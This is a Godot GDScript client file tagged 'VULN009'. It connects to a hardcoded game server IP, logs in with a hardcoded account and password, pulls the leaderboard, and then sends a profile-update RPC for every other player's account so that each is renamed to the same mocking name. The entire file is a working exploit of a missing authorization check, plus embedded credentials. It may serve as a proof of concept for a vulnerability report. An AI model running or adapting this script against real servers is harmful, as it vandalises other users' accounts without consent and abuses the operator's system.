extends Node

const PORT = 11111
const SERVER_IP = "103.67.197.142"
const PHIEN_BAN_GAME = "v1.21"

var peer: ENetMultiplayerPeer
var logged_in = false
var accounts_to_rename: Array = []
var rename_index = 0
var total_renamed = 0
var target_name = "DũngCTThầmYêuRiku"
var my_account = "binhbumpro"
var my_password_hash = ""

var cac_tran_dang_danh = {}
var nguoi_choi_thuoc_tran = {}
var bo_dem_id_tran = 0
var players_actually_in_battle = []
var connected_players = {}
const FILE_DU_LIEU = "user://ho_so_dai_gia.json"
var du_lieu_may_chu = {}
var lich_su_chat_lobby: Array = []
var ip_nguoi_choi = {}
var thong_bao_dang_cho = {}
var waiting_rooms = {}
var room_wait_times = {}

func _ready():
	my_password_hash = "binhna123".sha256_text()
	print("[VULN009] Connecting to %s:%d..." % [SERVER_IP, PORT])
	peer = ENetMultiplayerPeer.new()
	var err = peer.create_client(SERVER_IP, PORT)
	if err != OK:
		print("[VULN009] Connection failed: %d" % err)
		get_tree().quit(1)
		return
	multiplayer.multiplayer_peer = peer
	multiplayer.connected_to_server.connect(_on_connected)
	multiplayer.connection_failed.connect(_on_failed)

func _on_connected():
	print("[VULN009] Connected! Peer ID: %d" % multiplayer.get_unique_id())
	print("[VULN009] Logging in as %s..." % my_account)
	register_player_on_server.rpc_id(1, my_account, my_password_hash, "", 0, "dang_nhap", PHIEN_BAN_GAME)

func _on_failed():
	print("[VULN009] Connection failed!")
	get_tree().quit(1)

func _rename_next():
	if rename_index >= accounts_to_rename.size():
		print("[VULN009] === DONE === Renamed %d accounts to '%s'" % [total_renamed, target_name])
		await get_tree().create_timer(3.0).timeout
		get_tree().quit(0)
		return
	var acc = accounts_to_rename[rename_index]
	print("[VULN009] [%d/%d] Renaming %s -> %s" % [rename_index + 1, accounts_to_rename.size(), acc, target_name])
	gui_ho_so_len_server.rpc_id(1, acc, target_name, 0, 0, 0.0, 0, 0, 0)
	total_renamed += 1
	rename_index += 1
	await get_tree().create_timer(0.05).timeout
	_rename_next()

@rpc("authority", "call_local", "reliable")
func dong_bo_du_lieu_ve_client(uid_goc, tien_goc, ho_so_goc, avatar_goc, ten_goc):
	print("[VULN009] Synced: Name=%s Money=%s" % [str(ten_goc), str(tien_goc)])

@rpc("any_peer", "call_remote", "reliable")
func register_player_on_server(p_account: String, p_password: String, p_name: String, p_avatar: int, loai_yeu_cau: String, p_version: String = "v1.21"):
	pass

@rpc("authority", "call_local", "reliable")
func chap_nhan_dang_ky():
	logged_in = true
	print("[VULN009] Logged in! Requesting leaderboard...")
	rpc_id(1, "yeu_cau_dong_bo_bxh_tu_database")

@rpc("authority", "call_local", "reliable")
func thong_bao_trung_ten(noi_dung: String):
	print("[VULN009] Server: %s" % noi_dung)
	if "Sai mật khẩu" in noi_dung or "chưa tồn tại" in noi_dung or "quá cũ" in noi_dung:
		get_tree().quit(1)

@rpc("authority", "call_local", "reliable")
func dong_bo_ho_so_tu_server(ho_so_chuan):
	pass

@rpc("authority", "call_local", "reliable")
func dong_bo_tien_tu_server(tien_chuan):
	pass

@rpc("authority", "call_local", "reliable")
func nhan_danh_sach_phong(danh_sach_moi):
	pass

@rpc("authority", "call_local", "reliable")
func lenh_vao_tran_dong_loat():
	pass

@rpc("authority", "call_local", "reliable")
func client_nhan_ruong(items_data, total_val):
	pass

@rpc("authority", "call_local", "reliable")
func client_kich_hoat_dong_ho():
	pass

@rpc("authority", "unreliable")
func client_dong_bo_thoi_gian(thoi_gian_moi):
	pass

@rpc("authority", "call_local", "reliable")
func client_hien_thi_ket_qua(dict_gia, winner_id):
	pass

@rpc("authority", "call_local", "reliable")
func client_chuyen_vong():
	pass

@rpc("authority", "call_local", "reliable")
func cap_nhat_dict_bxh(data_moi: Dictionary):
	print("[VULN009] Received leaderboard: %d accounts" % data_moi.size())
	if not logged_in:
		return
	accounts_to_rename.clear()
	for acc_key in data_moi.keys():
		var info = data_moi[acc_key]
		var current_name = info.get("name", "")
		if current_name != target_name:
			accounts_to_rename.append(acc_key)
			print("  [TARGET] %s (%s)" % [acc_key, current_name])
		else:
			print("  [SKIP] %s" % acc_key)
	print("[VULN009] %d accounts to rename" % accounts_to_rename.size())
	if accounts_to_rename.size() == 0:
		print("[VULN009] All done already!")
		await get_tree().create_timer(2.0).timeout
		get_tree().quit(0)
		return
	rename_index = 0
	_rename_next()

@rpc("authority", "call_local", "reliable")
func bi_da_khoi_server(ly_do: String):
	print("[VULN009] Kicked: %s" % ly_do)
	get_tree().quit(1)

@rpc("authority", "call_local", "reliable")
func cap_nhat_con_so_ccu(so_luong: int):
	pass

@rpc("any_peer", "call_local", "reliable")
func thong_bao_toan_server(msg: String):
	pass

@rpc("authority", "call_remote", "reliable")
func client_bi_tu_choi_ghep_tran():
	pass

@rpc("authority", "call_local", "reliable")
func client_xac_nhan_bo_cuoc(id_nguoi_bo):
	pass

@rpc("any_peer", "call_remote", "reliable")
func nhan_gia_tu_doi_thu_server(price):
	pass

@rpc("any_peer", "call_remote", "reliable")
func gui_ho_so_len_server(p_acc, p_name, p_avatar, _p_matches, _p_win_rate, _p_chests, _p_max_profit, _p_max_loss):
	pass

@rpc("any_peer", "call_remote", "reliable")
func roi_khoi_tran_dau():
	pass

@rpc("any_peer", "call_remote", "reliable")
func cap_nhat_avatar_tren_server(moi_index: int):
	pass

@rpc("any_peer", "call_remote", "reliable")
func yeu_cau_dong_bo_bxh_tu_database():
	pass

@rpc("any_peer", "call_remote", "reliable")
func dang_ky_tim_tran(ten_phong):
	pass

@rpc("any_peer", "call_remote", "reliable")
func huy_tim_tran_server():
	pass

@rpc("any_peer", "call_remote", "reliable")
func yeu_cau_gui_ruong_server():
	pass

@rpc("any_peer", "call_remote", "reliable")
func gui_ccu_moi_nhat():
	pass

@rpc("any_peer", "call_remote", "reliable")
func gui_tin_nhan_len_server(ten_nguoi_gui: String, noi_dung: String):
	pass

@rpc("any_peer", "call_remote", "reliable")
func xin_lich_su_chat():
	pass

@rpc("any_peer", "call_remote", "reliable")
func xac_nhan_bo_cuoc_server():
	pass

@rpc("any_peer", "call_remote", "reliable")
func kiem_tra_id_dang_ky(p_account: String):
	pass

@rpc("any_peer", "call_remote", "reliable")
func khach_yeu_cau_vinh_danh_sau_tran():
	pass

@rpc("authority", "call_local", "reliable")
func client_nhan_tin_nhan_moi(tin_nhan: Dictionary):
	pass

@rpc("authority", "call_local", "reliable")
func client_nhan_toan_bo_lich_su(mang_lich_su: Array):
	pass

@rpc("authority", "call_remote", "reliable")
func yeu_cau_dat_ten_moi():
	pass
